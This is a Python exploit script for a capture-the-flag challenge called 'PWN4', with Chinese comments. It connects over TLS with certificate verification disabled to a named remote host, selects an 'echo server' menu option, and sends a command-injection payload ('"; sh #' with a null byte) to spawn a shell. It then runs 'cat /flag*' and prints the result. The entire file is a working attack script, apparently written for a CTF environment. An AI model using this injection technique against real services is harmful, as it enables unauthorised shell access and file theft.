#!/usr/bin/env python3
# PWN4 远程打靶 —— 宿主机直连（标准库），命令注入
import socket, ssl, time, sys

host = "p5h5wulh52q3bqznsdllf7ajfq.env.ctf2.wetolink.com"
ip = "117.21.200.176"
port = 9997

PAYLOAD = b'"; sh #\x00'

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
s = ctx.wrap_socket(socket.create_connection((ip, port), timeout=15), server_hostname=host)
s.settimeout(5)

def recvuntil(marker, timeout=8):
    data = b""
    s.settimeout(timeout)
    while not data.endswith(marker):
        try:
            d = s.recv(1)
        except Exception:
            break
        if not d:
            break
        data += d
    return data

recvuntil(b"4. Exit")
s.sendall(b"2\n")                 # 2. echo server
recvuntil(b"echo items :")
s.sendall(PAYLOAD)                # 命令注入
time.sleep(0.5)                    # 等 /bin/sh 起来
s.sendall(b"cat /flag* 2>&1; echo DONE\n")
time.sleep(1)
out = b""
s.settimeout(2)
try:
    while True:
        d = s.recv(4096)
        if not d:
            break
        out += d
except Exception:
    pass
sys.stdout.buffer.write(b"=== OUTPUT ===\n" + out + b"\n")
s.close()
